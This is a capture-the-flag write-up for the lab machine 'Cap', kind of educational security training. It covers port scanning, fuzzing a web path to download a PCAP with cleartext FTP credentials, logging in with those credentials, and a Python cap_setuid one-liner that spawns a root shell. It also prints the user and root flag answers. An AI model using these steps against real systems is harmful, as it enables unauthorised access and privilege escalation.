Machine 1 - Cap (Easy)

# Write Up
## User Flag
### Nmap
Start off with a quick nmap scan:
```
$ nmap -A 10.10.10.245
...
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 fa:80:a9:b2:ca:3b:88:69:a4:28:9e:39:0d:27:d5:75 (RSA)
|   256 96:d8:f8:e3:e8:f7:71:36:c5:49:d5:9d:b6:a4:c9:0c (ECDSA)
|_  256 3f:d0:ff:91:eb:3b:f6:e1:9f:2e:8d:de:b3:de:b2:18 (ED25519)
80/tcp open  http    Gunicorn
|_http-server-header: gunicorn
|_http-title: Security Dashboard
...
```

### 80/tcp
Browsing to the web server, we are presented with a webapp:

<img width="860" height="610" alt="image" src="https://github.com/user-attachments/assets/a4ae6c91-e17b-4ae7-8bf8-c1685a5065ac" />


Clicking around, we find a very interesting section of the site that appears to provide PCAP downloads:

<img width="538" height="774" alt="image" src="https://github.com/user-attachments/assets/17707fac-673b-4989-9a97-5954e8465736" />

I can use `ffuf` to enumerate other URIs that may exist.

1. Generate a wordlist
```
echo {0..100..1} | tr ' ' '\n' > wordlist.txt
```
2. Run `ffuf` with the wordlist
```
ffuf -u http://10.10.10.245/data/FUZZ -w wordlist.txt
```

I got a 200 response for `http://10.10.10.245/data/0`. Browsing there presents me with the ability to download a PCAP. 

<img width="1075" height="421" alt="image" src="https://github.com/user-attachments/assets/d81d7c97-02de-4156-873a-c8b9181887c4" />

There is some cleartext FTP traffic that was captured. In Wireshark, I right-click and `Follow` the `TCP Stream`:

<img width="509" height="411" alt="image" src="https://github.com/user-attachments/assets/8d524069-c606-4db6-9592-d906fbaac55f" />

### User Flag
1. Connect to Cap via FTP
```
ftp nathan@10.10.10.245
```
2. Enumerate the directory
```
ftp> dir
```
3. Grab `user.txt`
```
get user.txt
```

<details>
<summary>Click to reveal user flag</summary>
1b20f898d17c8a8e00e0d7b2003e4721
</details>

> You also can SSH into the machine with these creds, which is probably the better way to go about this

## Root Flag

### linPEAS
Can use linPEAS to find SUID binaries, and files with permissions that we can abuse:

On my Kali box, I pull down linpeas.sh from the official GitHub repo. Then I `scp` it over to the target machine:
```
$ scp linpeas.sh nathan@10.10.10.245:/home/nathan
```

Then run linPEAS. There is a lot of output, but the most interesting result is:
```
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

The `cap_setuid` capability allows Python to set its own UID, which essentially means we can use it like `su` by setting the UID to 0 (root):
```
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/sh")'
```

This returns a shell where we are root:
```
# id
uid=0(root) gid=1001(nathan) groups=1001(nathan)
```

Now we just `cd` into the root directory and read the `root.txt` file:
```
# cd /root
# cat root.txt
```

### Root Flag
<details>
<summary>Click to reveal root flag</summary>
ce693958e0b4f5be23b7c0b6cadcb71b
</details>